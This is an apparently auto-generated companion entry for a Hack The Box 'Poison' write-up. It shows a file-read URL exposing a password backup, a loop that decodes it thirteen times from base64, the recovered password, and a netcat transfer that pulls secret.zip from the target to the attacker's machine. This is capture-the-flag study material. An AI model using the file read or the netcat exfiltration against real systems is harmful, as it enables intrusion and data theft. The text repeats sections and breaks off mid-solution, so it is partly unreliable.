# Write Up Poison

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AB5201294EB00BC8`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Poison/IceL0rd-Poison.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Poison/IceL0rd-Poison.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

After submitting the php files, 1 was useful; listfiles.php After submitting listfiles.php , we see the following. Now we want to see the contents of the file. view-source:http://{target_ip}/browse.php?file=pwdbackup.txt We see that it ’ s 13 times encoded with base64, in order to decrypt it I used bash one liner. base64=$(cat base64-encoded.txt); for i in $(seq 1 13); do base64=$(echo $base64 | tr -d ' ' | base64 -d); done; echo $base64 Charix!2#4%6&8(0

## Concept

After submitting the php files, 1 was useful; listfiles.php After submitting listfiles.php , we see the following. Now we want to see the contents of the file. view-source:http://{target_ip}/browse.php?file=pwdbackup.txt We see that it ’ s 13 times encoded with base64, in order to decrypt it I used bash one liner. base64=$(cat base64-encoded.txt); for i in $(seq 1 13); do base64=$(echo $base64 | tr -d ' ' | base64 -d); done; echo $base64 Charix!2#4%6&8(0

## Objective

Reproduce the documented solution for Write Up Poison and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Post-Exploitation

## Tools

nmap, netcat, file

## Phases

### exploitation: Post-Exploitation

We can see there is a filed called; secret.zip . I transferred the file to my system. Kali System: nc -lnvp 1234 > secrets.zip Target System: nc -nv {target_ip} 1234 < secret.zip We can unzip it because the password is: Charix!2#4%6&8(0 unzip secret.zip When reading out the secret file, we couldn ’ t read it.

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Poison/IceL0rd-Poison.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Poison/IceL0rd-Poison.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
